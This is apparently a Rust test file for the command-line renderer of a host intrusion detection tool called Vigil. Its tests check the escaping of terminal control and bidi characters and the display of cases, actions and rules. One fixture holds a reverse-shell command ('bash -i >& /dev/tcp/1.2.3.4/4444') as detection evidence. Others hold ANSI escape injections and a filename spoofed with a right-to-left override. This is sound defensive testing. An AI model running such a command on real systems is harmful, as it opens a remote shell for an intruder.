// SPDX-License-Identifier: Apache-2.0
use serde_json::json;
use vigil_cli::render::*;
use vigil_proto::ipc::*;

#[test]
fn escape_untrusted_neutralises_controls() {
    assert_eq!(escape_untrusted("a\x1b[31mb\n\u{9b}"), "a\\x1b[31mb\\x0a\\xc2\\x9b");
    assert_eq!(escape_untrusted("tab\there\x7f"), "tab\\x09here\\x7f");
    assert_eq!(escape_untrusted("çğü /tmp/x"), "çğü /tmp/x");
}

#[test]
fn status_renders_rss_and_mode() {
    let s = StatusReport { options: Default::default(), held: 0, ceiling: "remediate".into(), last_seq: 0,
        mode: Mode::Shadow,
        profile: "desktop".into(),
        processes: vec![ProcStat { name: "vigil-core".into(), pid: 9, rss_kb: 1024, cpu_percent: 0.25 }],
        events_per_sec: 3.5,
        drops: 2,
        open_cases: 1,
        watched_files: 0,
        watch_overflow: vec![],
        drops_critical: 0,
        lag_ms: 0,
    };
    let out = render_status(&s);
    assert!(out.contains("mode: shadow"), "{out}");
    assert!(out.contains("vigil-core") && out.contains("1.0 MiB") && out.contains("0.2%"), "{out}");
    assert!(out.contains("drops: 2") && out.contains("open cases: 1"), "{out}");
}

#[test]
fn case_render_shows_rules_and_actions() {
    let c = json!({
        "id": 7, "severity": "critical", "updated": "2026-12-07T10:00:00.000Z",
        "findings": [{"rule_id": "reverse_shell_args", "severity": "critical", "subject": {"pid": 11, "start_time_ns": 5},
                      "evidence": {"argv": "bash -i >& /dev/tcp/1.2.3.4/4444 \u{1b}[2J"}}],
        "processes": [], "files": [], "ports": [],
        "actions": [{"id": "a-3-0", "action": {"action": "freeze_process", "targets": []}, "status": "active"}]
    });
    let out = render_case(&c);
    assert!(out.contains("case 7") && out.contains("critical"), "{out}");
    assert!(out.contains("reverse_shell_args") && out.contains("pid 11"), "{out}");
    assert!(out.contains("a-3-0") && out.contains("freeze_process") && out.contains("active"), "{out}");
    assert!(!out.contains('\x1b'), "evidence must be escaped: {out:?}");
}

#[test]
fn json_flag_prints_raw_json() {
    let replies = vec![FromCore::Ok, FromCore::Verify { records: 3, first_bad: None, removed_before: None, unrecorded_removal: false }];
    let out = render_replies(&replies, true);
    let lines: Vec<serde_json::Value> = out.lines().map(|l| serde_json::from_str(l).unwrap()).collect();
    assert_eq!(lines.len(), 2);
    assert_eq!(lines[1]["records"], 3);
    let human = render_replies(&replies, false);
    assert!(human.contains("3 records") && human.contains("chain intact"), "{human}");
}

#[test]
fn decision_render_uses_summary_language() {
    let d = json!({"seq": 4, "time": "t", "kind": "decision", "case_id": 2,
                   "summary": {"en": "Shell.\nX", "tr": "Kabuk."}});
    assert!(render_decision(&d, false).contains("Shell.\\x0aX"));
    assert!(render_decision(&d, true).contains("Kabuk."));
}

#[test]
fn escape_untrusted_neutralises_bidi_and_invisible_format_characters() {
    // "exe.txt" that renders as "txt.exe": right-to-left override.
    assert_eq!(escape_untrusted("a\u{202e}txt.exe"), "a\\u{202e}txt.exe");
    for c in ['\u{2066}', '\u{2067}', '\u{2068}', '\u{2069}', '\u{200b}', '\u{feff}', '\u{061c}', '\u{200e}'] {
        assert!(!escape_untrusted(&format!("x{c}y")).contains(c), "U+{:04X}", c as u32);
    }
    assert_eq!(escape_untrusted("Türkçe çalışıyor"), "Türkçe çalışıyor");
}

#[test]
fn more_invisible_characters_and_literal_backslashes() {
    for c in ['\u{2028}', '\u{2029}', '\u{00ad}', '\u{180e}', '\u{034f}', '\u{fff9}', '\u{e0041}', '\u{fe0f}', '\u{3164}'] {
        assert!(!escape_untrusted(&format!("a{c}b")).contains(c), "U+{:04X}", c as u32);
    }
    // A file literally named `\u{202e}x` must not look like an escaped override.
    assert_eq!(escape_untrusted("\\u{202e}x"), "\\\\u{202e}x");
}

#[test]
fn status_warns_when_watch_caps_were_hit() {
    let s = StatusReport { options: Default::default(), held: 0, ceiling: "remediate".into(), last_seq: 0,
        mode: Mode::Enforce,
        profile: "desktop".into(),
        processes: vec![],
        events_per_sec: 0.0,
        drops: 0,
        open_cases: 0,
        watched_files: 12,
        watch_overflow: vec!["/home/u\x1b[2J: .mozilla/firefox/*/cookies.sqlite".into()],
        drops_critical: 0,
        lag_ms: 0,
    };
    let out = render_status(&s);
    assert!(out.contains("watched files: 12"), "{out}");
    assert!(out.contains("warning") && out.contains(".mozilla/firefox/*/cookies.sqlite"), "{out}");
    assert!(!out.contains('\x1b'), "escaped: {out}");
}

#[test]
fn verify_names_segments_removed_by_the_budget() {
    let out = render_replies(&[FromCore::Verify { records: 5, first_bad: None, removed_before: Some(4), unrecorded_removal: false }], false);
    assert!(out.contains("5 records") && out.contains("chain intact"), "{out}");
    assert!(out.contains("segments before 4 were removed"), "{out}");
    let broken = render_replies(&[FromCore::Verify { records: 5, first_bad: Some(6), removed_before: Some(4), unrecorded_removal: false }], false);
    assert!(broken.contains("chain broken at record 6") && broken.contains("segments before 4 were removed"), "{broken}");
    let whole = render_replies(&[FromCore::Verify { records: 5, first_bad: None, removed_before: None, unrecorded_removal: false }], false);
    assert!(!whole.contains("removed"), "{whole}");
}

#[test]
fn status_shows_critical_losses_and_lag() {
    let s = StatusReport { options: Default::default(), held: 0, ceiling: "remediate".into(), last_seq: 0,
        mode: Mode::Enforce,
        profile: "server".into(),
        processes: vec![],
        events_per_sec: 0.0,
        drops: 19,
        open_cases: 0,
        watched_files: 0,
        watch_overflow: vec![],
        drops_critical: 9,
        lag_ms: 50,
    };
    let out = render_status(&s);
    assert!(out.contains("drops: 19 (critical: 9)") && out.contains("lag: 50 ms"), "{out}");
}

#[test]
fn verify_warns_about_removals_without_a_budget_record() {
    let out = render_replies(&[FromCore::Verify { records: 5, first_bad: None, removed_before: Some(4), unrecorded_removal: true }], false);
    assert!(out.contains("removed without a budget record"), "{out}");
}

#[test]
fn actions_render_with_case_status_and_a_plain_description() {
    let a = vec![
        ActionEntry {
            id: "a-1".into(),
            case: 7,
            action: Action::FreezeProcess { targets: vec![vigil_proto::ProcessKey { pid: 42, start_time_ns: 1 }], scripts: vec![] },
            status: "active".into(),
            reversible: true,
        },
        ActionEntry { id: "a-2".into(), case: 7, action: Action::BlockPort { proto: vigil_proto::Proto::Tcp, port: 6379 }, status: "undone".into(), reversible: false },
    ];
    let out = render_actions(&a);
    assert!(out.contains("a-1") && out.contains("7") && out.contains("active") && out.contains("freeze pid 42"), "{out}");
    assert!(out.contains("block tcp/6379") && out.contains("undone"), "{out}");
    assert_eq!(describe_action(&a[0].action, true), "pid 42 dondur");
}

#[test]
fn exceptions_render_and_escape_untrusted_text() {
    let e = vec![ExceptionEntry { subvol: 0,
        id: 3,
        rule: "portless_listener".into(),
        exe: "/usr/sbin/pkt\x1b[2J".into(),
        file: Some((1, 2, 3)), ctime: None,
        note: "dhcp".into(),
        added: "2026-12-09T20:00:00Z".into(),
        by_uid: 0,
        hits: 5,
        last_hit: None,
    }];
    let out = render_exceptions(&e);
    assert!(out.contains("portless_listener") && out.contains("\\x1b[2J") && out.contains("pinned") && out.contains("dhcp"), "{out}");
    assert!(!out.contains('\x1b'));
    assert_eq!(render_exceptions(&[]), "no exceptions\n");
}

#[test]
fn tamper_events_render_plainly() {
    let ev = vigil_proto::Event {
        schema: vigil_proto::SCHEMA_VERSION.into(),
        seq: 1,
        boot_ns: 1_000_000,
        process: vigil_proto::ProcessRef { pid: 70, tid: 70, start_time_ns: 1, uid: 0, gid: 0, cgroup_id: 1, comm: "kill".into() },
        kind: vigil_proto::EventKind::Tamper(vigil_proto::TamperEvent { op: vigil_proto::TamperOp::Signal, target_pid: 500, detail: 9 }),
    };
    let out = render_event(&ev);
    assert!(out.contains("REFUSED signal 9 to Vigil pid 500"), "{out}");
}

#[test]
fn boot_state_renders_changes_or_unchanged() {
    let out = render_replies(&[FromCore::Boot { pending: vec!["changed /boot/initrd\x1b[2J".into()], files: 12 }], false);
    assert!(out.contains("changed /boot/initrd\\x1b[2J") && out.contains("sudo vigil boot accept"), "{out}");
    let out = render_replies(&[FromCore::Boot { pending: vec![], files: 12 }], false);
    assert!(out.contains("unchanged") && out.contains("12"), "{out}");
}

#[test]
fn rules_render_with_state_and_language() {
    let r = |id: &str, state: &str| RuleInfo {
        id: id.into(),
        title: "A server process started a shell".into(),
        title_tr: "Bir sunucu süreci kabuk başlattı".into(),
        severity: "critical".into(),
        on: "exec".into(),
        respond: vec!["freeze".into(), "kill".into()],
        state: state.into(),
        source: "/etc/vigil/rules.d/90-gui.toml".into(),
    };
    let text = render_replies_lang(&[FromCore::Rules { rules: vec![r("server_spawns_shell", "notify_only"), r("other", "default")] }], false, false);
    assert!(text.contains("server_spawns_shell") && text.contains("notify_only") && text.contains("A server process started a shell"), "{text}");
    assert!(text.contains("90-gui.toml"), "a changed rule names the file that changed it: {text}");
    let tr = render_replies_lang(&[FromCore::Rules { rules: vec![r("x", "off")] }], false, true);
    assert!(tr.contains("Bir sunucu süreci kabuk başlattı"), "{tr}");
}
